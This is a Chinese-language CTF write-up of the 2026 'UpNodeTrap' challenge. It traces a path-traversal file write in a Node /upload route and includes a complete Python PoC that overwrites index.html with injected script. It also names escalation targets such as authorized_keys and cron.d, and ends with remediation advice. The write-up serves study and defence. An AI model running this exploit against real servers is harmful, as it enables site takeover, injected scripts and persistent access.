---
赛事: 第三届「长城杯」网数智安全大赛（防护赛）半决赛
年份: 2026
阶段: 半决赛
题目: UpNodeTrap
方向: Pwn/Web 混合（Node 运行时识别 · JS 审计 · /upload 任意文件写 · 覆盖 index.html 拿存储型 XSS）
来源:
  - 博客园 Alexander17《CISCN&长城杯 半决赛 awdp pwn-all-break》
  - https://www.cnblogs.com/alexander17/p/19761028
  - 博客园 seyedog《2026 CISCNx长城杯半决赛复盘》
  - https://www.cnblogs.com/seyedog/p/19814241
  - 附件一手源码：https://github.com/CTF-Archives/2025-CCB-CISCN-Semis → UpNodeTrap.zip（本轮已下载并解包核对）
抓取时间: 2026-12-13
完整度: 完整（附件 app.js / index.html 逐行核对 + 两篇公开题解；含对公开题解 payload 有效性的反证，见第六节）
---

# UpNodeTrap

- 方向：Pwn（实为 Node 运行时 + JS 逻辑漏洞）
- 附件 `UpNodeTrap.zip`（43,048,255 B，5 个条目）：

| 条目 | 大小 | 说明 |
|---|---|---|
| `app.js` | 2848 B | **真正的漏洞所在** |
| `index.html` | 6229 B | GeekOS v0.0.1 终端模拟页 |
| `ld-linux-x86-64.so.2` | 215,000 B | 加载器 |
| `libc.so.6` | 1,926,232 B | glibc |
| `pwn` | 128,795,744 B | **Node v25.8.0 官方运行时本体** |

- 官方题面（攻击/防御描述相同）：

> A lightweight Node-based service has been deployed to handle file uploads.
> The developer claims the system is "safe and sandboxed".
> However, strange crashes have been reported under specific inputs.
> Can you discover a way to seize control?

题面在把人往 native pwn 上引（"strange crashes"、"seize control"、128 MB 的 ELF + libc + ld），但真正的漏洞在 `app.js`。

## 一、第一步：确认那个 128 MB 的 ELF 只是 Node

用 IDA 看入口即可确认：

| 符号 | 地址 |
|---|---|
| `main` | `0x1ce47f0` |
| `node::Start` | `0x8b1460` |
| `node::sea::FixupArgsForSEA` | `0x9d3520` |
| `node::NodeMainInstance::Run` | `0x965db0` |

`main` 反编译等价于：

```c
int main(int argc, char **argv, char **envp) {
    return node::Start(argc, argv, envp);
}
```

`node::Start` 只走标准启动路径：`sea::FixupArgsForSEA` → `InitializeOncePerProcessInternal` → `LoadSnapshotData` → `NodeMainInstance::Run`。没有题目自定义的 native bridge，没有额外危险导出。

运行时自证（`pwn` 就是 node，支持 `-p`）：

```bash
./pwn -p 'process.version'
./pwn -p 'require("node:sea").isSea()'
```

结果 `v25.8.0`、`isSea()` 为 `false` —— 既不是自研二进制，也不是带内嵌资源的单文件 SEA 应用。

> **本题最大的时间坑**：花几小时逆 V8 / Node 运行时毫无产出。正确动作是先跑 `-p` 确认版本，再切去看 JS。

## 二、`app.js` 全文审计（一手源码，103 行）

路由表（`app.js`，行号为一手核对）：

| 行 | 方法 | 路径 | 行为 |
|---|---|---|---|
| 20-30 | GET | `/`、`/index` | **每次请求重新** `fs.readFile(__dirname/index.html)` |
| 32-34 | GET | `/health` | `{status:'ok'}` |
| 36-38 | GET | `/time` | `{time: ISO}` |
| 40-42 | GET | `/random` | `{value: Math.random()}` |
| 44-50 | GET | `/env` | `{platform, arch, memory}` |
| 52-58 | — | `/files` | **整段被注释掉**（唯一的目录列举接口没了） |
| 60-67 | POST | `/echo` | 原样回显 body |
| 69-97 | POST | `/upload` | **任意文件写** |
| 98 | — | 其他 | 404 |

`/upload` 原文（`app.js:69-97`）：

```js
if (req.method === 'POST' && req.url === '/upload') {
    let body = '';
    req.on('data', chunk => {
      body += chunk.toString();
    });
    req.on('end', () => {
      let data;
      try {
        data = JSON.parse(body);
      } catch {
        return sendJSON(res, 400, { error: 'Request payload is not valid JSON.' });
      }
      const { filename, content } = data;
      if (!filename || !content) {
        return sendJSON(res, 400, { error: 'Missing required fields: filename or content.' });
      }
      const filePath = path.join(uploadsDir, filename);
      fs.writeFile(filePath, content, err => {
        if (err) {
          return sendJSON(res, 500, { error: 'Unable to persist file to storage.' });
        }
        sendJSON(res, 200, {
          status: 'Upload completed.',
          location: filePath
        });
      });
    });
    return;
  }
```

`uploadsDir = path.join(__dirname, 'uploads')`（`app.js:8`）。`filename` 完全可控，**没有 `..` 检查、没有绝对路径检查、没有 `path.resolve` 后的目录前缀比对**。`path.join` 只拼接，`fs.writeFile` 才按文件系统语义解析 `../`。

> Node 与 Python 的差异要记一笔：`path.join('/a', '/etc/x')` 在 Node 里得到 `/a/etc/x`（**绝对路径不会像 `os.path.join` 那样重置基路径**）。所以这里只能用 `../` 相对穿越，`filename: "/etc/x"` 无效。

`/` 路由（`app.js:20-30`）：

```js
if (req.method === 'GET' && (req.url === '/' || req.url === '/index')) {
    fs.readFile(path.join(__dirname, 'index.html'), (err, data) => {
      if (err) {
        res.writeHead(500);
        return res.end('Error loading page');
      }
      res.writeHead(200, { 'Content-Type': 'text/html' });
      res.end(data);
    });
    return;
  }
```

**每次请求都重读磁盘**，所以覆盖 `index.html` 立刻生效，不需要重启。

## 三、`index.html` 本体：GeekOS 假终端 + 一处 `eval`

一手核对（305 行）：一个纯前端终端模拟器，`help` 列出 `help clear echo date whoami uname matrix hack upload calc ascii reboot`。全部是 `printLine` 假输出，**除了 `calc`**：

```js
if (command.startsWith("calc ")) {
    try {
      const result = eval(command.slice(5));      // index.html:196
      printLine("Result: " + result);
    } catch {
      printLine("Invalid expression");
    }
    return;
  }
```

`upload` 命令（`index.html:235-275`）会 `fetch("/upload", {filename: file.name, content: reader.result})` —— 这就是 `/upload` 的正常入口，文件名来自 `file.name`，同样不校验。

`eval` 在浏览器侧只影响自己，但两点值得记：
1. 它说明站点**本来就有代码执行语义**，两件事叠加（可控 JS 写入 + 页面被渲染）就是存储型 XSS。
2. `calc` 的 `eval` 在当前页面上下文，能读 `document.cookie`、能再 `fetch('/upload')` 链式利用。

## 四、利用：`filename: "../index.html"`

最小 PoC：把首页换成一段脚本页。

```python
#!/usr/bin/env python3
"""
UpNodeTrap — /upload 任意文件写
  POST /upload {"filename":"../index.html","content":"<html>..."}
  → 落点 __dirname/index.html（uploadsDir 的上级）
  → GET / 重新读盘，立刻生效
用法：python exp.py http://TARGET:9999
"""
import json
import sys
import urllib.request

TARGET = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:9999").rstrip("/")

PAGE = """<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>pwned</title></head>
<body>
<h1>pwned</h1>
<pre id="out">loading…</pre>
<script>
Promise.all([
  fetch('/env').then(r => r.json()),
  fetch('/time').then(r => r.json()),
  fetch('/random').then(r => r.json()),
]).then(([env, t, rnd]) => {
  document.getElementById('out').textContent = JSON.stringify({env, t, rnd}, null, 2);
});
</script>
</body></html>
"""


def post_json(url: str, obj: dict):
    body = json.dumps(obj).encode()
    req = urllib.request.Request(
        url, data=body, method="POST", headers={"Content-Type": "application/json"}
    )
    with urllib.request.urlopen(req, timeout=10) as resp:
        return resp.status, resp.read().decode(errors="replace")


def get(url: str) -> str:
    with urllib.request.urlopen(url, timeout=10) as resp:
        return resp.read().decode(errors="replace")


def main() -> int:
    status, text = post_json(f"{TARGET}/upload", {"filename": "../index.html", "content": PAGE})
    print(f"[*] POST /upload -> {status}")
    print(text)

    html = get(f"{TARGET}/")
    print("[*] GET / 前 200 字节：")
    print(html[:200])
    return 0 if "pwned" in html else 1


if __name__ == "__main__":
    raise SystemExit(main())
```

`/upload` 的应用层返回体里直接带 `location` 字段，即**服务端自己把落点告诉你**：

```json
{"status":"Upload completed.","location":"/app/uploads/../index.html"}
```

## 五、这条链到底能拿到什么（诚实结论）

`seyedog` 的题解说赛后交流得到的修法是「直接把路径固定为 `/upload/flag` 即可。很神奇，不是吗🤡」。

把附件核对完之后，这条链的**实际能力需要说清**：

1. **确认可用**：任意文件写（相对 `__dirname` 可用 `../`），落点由服务端在响应里回显；`/` 每次请求重读 `index.html`，覆盖即时生效。这两点有一手源码支撑。
2. **未确认**：写 `index.html` 只造成**存储型 XSS**，附件里**没有任何浏览器/爬虫/checker 会去访问首页**（`app.js` 里没有 bot 路由，也没有定时任务）。所以在纯服务端视角下，单靠覆盖 `index.html` 拿不到 RCE。
3. **`/env` 不是 flag 出口**：`app.js:44-50` 的 `/env` 只返回 `platform` / `arch` / `memory` 三个字段，**没有 `process.env`、没有 flag**。Alexander17 题解里那段 `fetch('/env')` 的 payload，按一手源码只能拿到这三项，**不能直接出 flag**。
4. **真正能往 RCE 走的路**（源码层面成立、但两篇题解都没走完，本方不下断言）：
   - 覆盖 `app.js` 无效（模块已加载进内存，Node 不热重载）；
   - 覆盖 `libc.so.6` / `ld-linux` 同样无效（运行中不改映射）；
   - 若外部有 `supervisor`/`pm2` 之类的守护进程周期性重启服务，覆盖 `app.js` 就等价于 RCE —— **附件里没有守护配置，无法证实**；
   - 若 AWDP 环境允许写 `~/.ssh/authorized_keys`、`/etc/cron.d/*`、`node_modules` 之类（取决于运行用户权限与目录外是否可写），才是这条任意写真正落地的方向。

## 六、防御要点

1. **落点常量化**：不接受客户端文件名，服务端生成 `<uuid>.<ext>`。这是最快也最彻底的修法（`seyedog` 记录的现场修法与之同向）。
2. 若必须保留原名：`path.basename(filename)` + `path.resolve(uploadsDir, name)` + `resolved.startsWith(path.resolve(uploadsDir) + path.sep)` 三件套，并拒 `\0`。
3. `fs.writeFile(filePath, content, { flag: 'wx' })`，禁止覆盖既有文件。
4. **`index.html` 启动时读进内存**，不要每请求重读磁盘 —— 否则任何文件写漏洞都直接升级为页面内容可控。
5. 上传目录与代码目录分卷挂载（`ro` / `noexec` / 或对象存储）。
6. `index.html` 里那个 `calc` 的 `eval` 该删 —— 它不是漏洞的来源，但它把「能写 HTML」放大成「能执行任意 JS」。

## 七、存疑与未获取

- sh 层：两篇题解都没贴 flag 字面值，本整理不臆造。
- Alexander17 的 `/env` payload 与一手源码不符（见第五节第 3 点），已在本 WP 中标注为公开题解的可疑处，不照抄。
- 题面写 "safe and sandboxed"，但 `app.js` 里**没有任何 sandbox 相关代码**（无 `vm`、无 `worker_threads`、无 `--experimental-permission`）。题面的 sandbox 指什么，未证实。
- `pwn` 是 128 MB 的标准 Node v25.8.0（`-p` 自证），是否被出题人打了补丁无法从 `-p` 判断；若原题确有 native 层考点，本轮公开资料未覆盖。
